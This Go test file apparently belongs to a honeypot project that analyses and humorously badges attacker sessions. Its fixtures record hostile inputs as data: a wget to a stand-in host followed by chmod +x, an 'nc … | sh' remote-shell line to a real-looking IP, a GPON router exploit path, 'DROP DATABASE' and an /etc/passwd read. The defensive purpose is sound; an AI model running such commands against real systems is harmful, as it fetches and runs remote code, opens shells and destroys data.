package badges

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestFallbackRoastUsesConnectionProtocol(t *testing.T) {
	for _, method := range []string{"pgsql/postgres", "https/test", "docker/api", "styx/guest"} {
		got := Evaluate(&ingest.SessionBundle{AuthMethod: method}, 12)
		if strings.Contains(got.FallbackRoast, "shell") || strings.Contains(got.FallbackArchetype, "SSH") {
			t.Errorf("%s got a shell-only fallback: %+v", method, got)
		}
	}
}

func TestEvaluateSolarisWrongArchAndChmod404(t *testing.T) {
	now := time.Now().UTC()
	b := &ingest.SessionBundle{
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		Password:  "123456",
		StartTime: now,
		EndTime:   now.Add(10 * time.Second),
		Events: []ingest.Event{
			{
				Kind:     "cmd",
				Input:    "uname -m; lscpu; apt-get update; wget http://bad.invalid/x -O /tmp/.x; chmod +x /tmp/.x",
				Output:   "sun4v\n-bash: lscpu: command not found\n-bash: apt-get: command not found\nHTTP request sent, awaiting response... 404 Not Found\n",
				ExitCode: 127,
			},
		},
	}

	got := Evaluate(b, 1)
	for _, want := range []string{"WRONG-ARCH", "BLIND-SCRIPTER", "CHMOD-A-404", "CRYPTO-BRO", "PASSWORD-CRIME"} {
		if !slices.Contains(got.Badges, want) {
			t.Errorf("expected badge %q in %v", want, got.Badges)
		}
	}
	for _, wantMissing := range []string{"lscpu", "apt-get"} {
		if !slices.Contains(got.MissingCommands, wantMissing) {
			t.Errorf("expected missing command %q in %v", wantMissing, got.MissingCommands)
		}
	}
	if got.ComedyScore < 30 {
		t.Errorf("expected high comedy score, got %d", got.ComedyScore)
	}
	fallbackText := strings.ToLower(got.FallbackName + " " + got.FallbackLatin + " " + got.FallbackRoast + " " + got.FallbackDignity)
	for _, forbidden := range []string{"solaris", "sparky-t4", "sparc"} {
		if strings.Contains(fallbackText, forbidden) {
			t.Errorf("fallback species text leaked victim token %q: %q", forbidden, fallbackText)
		}
	}
}

func TestLootDonorRequiresWriteOrHostileSample(t *testing.T) {
	now := time.Now().UTC()
	benignRead := &ingest.SessionBundle{
		Env:       "ubuntu-amd64",
		Hostname:  "ml-node-01",
		OS:        "Ubuntu 24.04.5 LTS x86_64",
		Arch:      "x86_64",
		StartTime: now,
		EndTime:   now.Add(5 * time.Second),
		Events:    []ingest.Event{{Kind: "cmd", Input: "sh"}},
		Samples: []ingest.Sample{
			{
				SHA256:  "32a02d5d62e0c5668547ebbd2c13f58f462d59a848984f97c6f79938e40804e5",
				Op:      "read",
				Path:    "/etc/passwd",
				Verdict: `{"severity":"benign","status":"analyzed"}`,
			},
		},
	}
	gotRead := Evaluate(benignRead, 1)
	if slices.Contains(gotRead.Badges, "LOOT-DONOR") {
		t.Errorf("benign read-only sample should not award LOOT-DONOR: %v", gotRead.Badges)
	}

	writeSample := *benignRead
	writeSample.Samples = []ingest.Sample{
		{
			SHA256: "deadbeef",
			Op:     "write",
			Path:   "/tmp/drop.sh",
		},
	}
	gotWrite := Evaluate(&writeSample, 1)
	if !slices.Contains(gotWrite.Badges, "LOOT-DONOR") {
		t.Errorf("write sample should award LOOT-DONOR: %v", gotWrite.Badges)
	}
}

func TestUnameCheckedNotLabeledNeverChecksUname(t *testing.T) {
	now := time.Now().UTC()
	b := &ingest.SessionBundle{
		Env:        "redstar",
		Hostname:   "kaesong-srv01",
		OS:         "Red Star OS 3.0 Server (Kaesong) i686",
		Arch:       "i686",
		AuthMethod: "telnet",
		StartTime:  now,
		EndTime:    now.Add(5 * time.Second),
		Events: []ingest.Event{
			{Kind: "cmd", Input: "uname -a 2>&1", Output: "Linux kaesong-srv01 2.6.32-201305.RSS3.i686\n"},
			{Kind: "cmd", Input: "cat /proc/cpuinfo 2>/dev/null | head -30", Output: "processor : 0\n"},
		},
	}
	got := Evaluate(b, 2)
	if strings.Contains(strings.ToLower(got.FallbackDignity), "never checks uname") {
		t.Errorf("session ran uname -a but got dignity %q", got.FallbackDignity)
	}
	if got.FallbackName == "The Architecture-Blind Crypto Tourist" {
		t.Errorf("session ran uname -a but got name %q", got.FallbackName)
	}
}

func TestSQLErrorsCountedInAssessment(t *testing.T) {
	b := &ingest.SessionBundle{
		AuthMethod: "pgsql/postgres",
		Events: []ingest.Event{
			{
				Kind:   "sql",
				Input:  "DROP DATABASE postgres",
				Output: "DROP DATABASE postgres;\n-- ERROR:  cannot drop the currently open database (55006)\n",
			},
			{
				Kind:   "sql",
				Input:  "CHECKPOINT",
				Output: "CHECKPOINT;\n-- CHECKPOINT\nVACUUM FULL;\n-- VACUUM\n",
			},
			{Kind: "sql", Input: "SELECT 1", ExitCode: 1},
		},
	}
	got := Evaluate(b, 3)
	if got.ErrorCount != 2 {
		t.Errorf("sql ErrorCount = %d, want 2", got.ErrorCount)
	}
}

func TestEvaluateHumanoidBadge(t *testing.T) {
	now := time.Now().UTC()
	b := &ingest.SessionBundle{
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-OpenSSH_9.9",
		StartTime:     now,
		EndTime:       now.Add(30 * time.Second),
		Keystrokes: &ingest.KeystrokeStats{
			TotalReads:           34,
			SingleCharReads:      33,
			Keystrokes:           33,
			Backspaces:           3,
			EditResumes:          1,
			BackspaceHesitations: 1,
			ArrowKeys:            2,
			IKISamples:           28,
			MedianIKIMS:          180,
			MeanIKIMS:            210,
			StddevIKIMS:          95,
			CVMilli:              452,
			BurstPauses:          2,
			ThinkSamples:         3,
			MedianThinkMS:        2100,
		},
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "whoami", Output: "root\n"},
			{TS: now.Add(5 * time.Second), Kind: "cmd", Input: "uname -a", Output: "SunOS sparky-t4 5.11\n"},
		},
	}

	got := Evaluate(b, 2)
	if !got.IsHumanoid {
		t.Fatalf("expected IsHumanoid=true, got score=%d signals=%v", got.HumanoidScore, got.HumanoidSignals)
	}
	if !slices.Contains(got.Badges, BadgeHumanoid) {
		t.Errorf("expected %q badge in %v", BadgeHumanoid, got.Badges)
	}
	if BadgeLabel(BadgeHumanoid) != "Humanoid" {
		t.Errorf("BadgeLabel = %q, want Humanoid", BadgeLabel(BadgeHumanoid))
	}
	if !strings.Contains(strings.ToLower(BadgeDescription(BadgeHumanoid)), "typing") {
		t.Errorf("unexpected BadgeDescription: %q", BadgeDescription(BadgeHumanoid))
	}
}

func TestHTTPRequestLineDoesNotAwardTypoFiend(t *testing.T) {
	now := time.Now().UTC()
	httpSess := &ingest.SessionBundle{
		AuthMethod:   "http/netlink-gpon-rce",
		LoginCommand: "POST /boaform/adminformLogout//boaform/admin/formSysCmd",
		StartTime:    now,
		EndTime:      now.Add(10 * time.Second),
		Events: []ingest.Event{
			{Kind: "http", Input: "POST /boaform/adminformLogout//boaform/admin/formSysCmd", Output: "POST /boaform/adminformLogout//boaform/admin/formSysCmd HTTP/1.0\n"},
			{Kind: "cmd", Input: "nc 185.221.64.112 4545|sh"},
			{Kind: "xfer", Output: `tool=nc target="185.221.64.112:4545" rx=0 tx=0 duration_ms=10000 status="connection timed out"`},
			{Kind: "http-response", Output: "status=302 body_bytes=0 streamed=false"},
		},
	}
	gotHTTP := Evaluate(httpSess, 2)
	if slices.Contains(gotHTTP.Badges, "TYPO-FIEND") {
		t.Errorf("normal HTTP exploit session should not receive TYPO-FIEND: %v", gotHTTP.Badges)
	}
	if gotHTTP.ErrorCount != 0 {
		t.Errorf("xfer telemetry event should not increment ErrorCount, got %d", gotHTTP.ErrorCount)
	}

	// An actual shell typo inside an HTTP exploit session still earns TYPO-FIEND.
	httpTypo := *httpSess
	httpTypo.Events = []ingest.Event{
		{Kind: "http", Input: "POST /boaform/adminformLogout//boaform/admin/formSysCmd"},
		{Kind: "cmd", Input: "unmae -a"},
	}
	if got := Evaluate(&httpTypo, 2); !slices.Contains(got.Badges, "TYPO-FIEND") {
		t.Errorf("shell typo in HTTP session should still receive TYPO-FIEND: %v", got.Badges)
	}

	// Raw HTTP sent over SSH still earns TYPO-FIEND.
	sshHTTP := &ingest.SessionBundle{
		AuthMethod: "password",
		Events: []ingest.Event{
			{Kind: "cmd", Input: "GET / HTTP/1.1"},
		},
	}
	if got := Evaluate(sshHTTP, 1); !slices.Contains(got.Badges, "TYPO-FIEND") {
		t.Errorf("raw HTTP over SSH should still receive TYPO-FIEND: %v", got.Badges)
	}
}
